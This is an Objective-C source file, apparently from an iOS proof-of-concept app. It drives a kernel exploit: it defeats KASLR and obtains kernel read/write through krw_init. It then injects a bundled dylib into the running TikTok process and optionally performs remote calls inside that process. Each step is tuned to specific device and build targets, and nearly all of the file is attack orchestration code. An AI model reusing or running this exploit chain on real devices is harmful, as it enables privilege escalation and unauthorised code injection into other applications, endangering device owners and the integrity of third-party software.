#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "rc_compat.h"
#import "remotecall.h"

#import <unistd.h>

static _Atomic BOOL gDemoKASLRMissObserved = NO;

static void DemoLog(NSString *line)
{
    NSLog(@"[Demo] %@", line);
    static NSFileHandle *handle;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        [NSFileManager.defaultManager createFileAtPath:path
                                              contents:nil
                                            attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @try {
        [handle writeData:data];
        fsync(handle.fileDescriptor);
    } @catch (__unused NSException *exception) {
    }
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);

    ReportRemoteCallStage(report, 1);
    BOOL injectionPassed = NO;
    NSError *injectionFailure = nil;
    if (attached && !krw_duo_worker_io_quarantined()) {
        NSString *payloadPath = [NSBundle.mainBundle
            pathForResource:@"MirsaLiveEdit" ofType:@"dylib"];
        NSData *payload = payloadPath.length ?
            [NSData dataWithContentsOfFile:payloadPath] : nil;
        DemoLog([NSString stringWithFormat:
            @"Injection payload path=%@ bytes=%lu",
            payloadPath ?: @"missing",
            (unsigned long)payload.length]);
        if (!payload.length) {
            injectionFailure = [NSError errorWithDomain:@"Demo"
                code:1 userInfo:@{NSLocalizedDescriptionKey:
                    @"injection payload missing"}];
            DemoLog(@"Dylib injection skipped: payload missing");
        } else {
            NSError *injectError = nil;
            BOOL injected = krw_duo_inject_dylib("TikTok", payload,
                ^(NSString *line) { DemoLog(line); }, &injectError);
            DemoLog([NSString stringWithFormat:
                @"Dylib injection target=TikTok pass=%d error=%@",
                injected, injectError.localizedDescription ?: @"none"]);
            injectionPassed = injected;
            if (!injected) {
                injectionFailure = injectError ?: [NSError errorWithDomain:@"Demo"
                    code:2 userInfo:@{NSLocalizedDescriptionKey:
                        @"injection failed"}];
            }
        }
    } else if (!attached) {
        injectionFailure = error ?: [NSError errorWithDomain:@"Demo"
            code:3 userInfo:@{NSLocalizedDescriptionKey:
                @"worker I/O attach failed"}];
    }

    if (!injectionPassed && attached &&
        !krw_duo_worker_io_quarantined()) {
        NSError *diagError = nil;
        BOOL diagPassed = krw_duo_diag_list_processes(
            ^(NSString *line) { DemoLog(line); }, &diagError);
        DemoLog([NSString stringWithFormat:
            @"Diagnostic process list pass=%d error=%@",
            diagPassed,
            diagError.localizedDescription ?: @"none"]);
    }

    BOOL overlayPassed = YES;
    if (injectionPassed && attached &&
        [NSProcessInfo.processInfo.arguments containsObject:@"--rc-overlay"]) {
        NSError *overlayError = nil;
        overlayPassed = krw_duo_remote_call(^(NSInteger stage) {
            ReportRemoteCallStage(report, stage);
        }, ^(NSString *line) {
            DemoLog(line);
        }, &overlayError);
        if (!overlayPassed) {
            DemoLog([NSString stringWithFormat:
                @"Duo RemoteCall failed: %@",
                overlayError.localizedDescription ?: @"unknown error"]);
        }
    }

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    BOOL passed = attached && injectionPassed && overlayPassed;
    if (!passed) {
        DemoLog([NSString stringWithFormat:
            @"Duo FINAL injection=%d error=%@",
            injectionPassed,
            injectionFailure.localizedDescription ?: @"none"]);
    } else {
        DemoLog(@"Duo FINAL injection=1 target=TikTok");
    }
    return passed;
}

static BOOL RunLegacy(KRWInfo info, void (^report)(DemoPhase))
{
    rc_compat_init(info.kernelSlide);

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    });

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSString *machine = nil;
        NSString *build = nil;
        RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
        if (target == RCDemoTargetUnsupported) {
            DemoLog([NSString stringWithFormat:@"unsupported target %@/%@",
                machine, build]);
            report(DemoPhaseFailed);
            return;
        }

        if (target == RCDemoTargetLegacy24B156) {
            NSString *error = nil;
            if (!RCBulkSessionAdmit(&error)) {
                DemoLog(error);
                report(DemoPhaseFailed);
                return;
            }
        }

        report(DemoPhaseKASLR);
        atomic_store(&gDemoKASLRMissObserved, NO);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR CACHE MISS"]) {
                atomic_store(&gDemoKASLRMissObserved, YES);
            }
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
            target == RCDemoTargetX1Phone24A446;
        if (x1RemoteCall &&
            atomic_load(&gDemoKASLRMissObserved)) {
            DemoLog(@"KASLR slide cached; open TikTok and tap do it again");
            report(DemoPhaseFailed);
            return;
        }
        BOOL passed = x1RemoteCall ? RunDuo(report) :
            RunLegacy(info, report);
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}
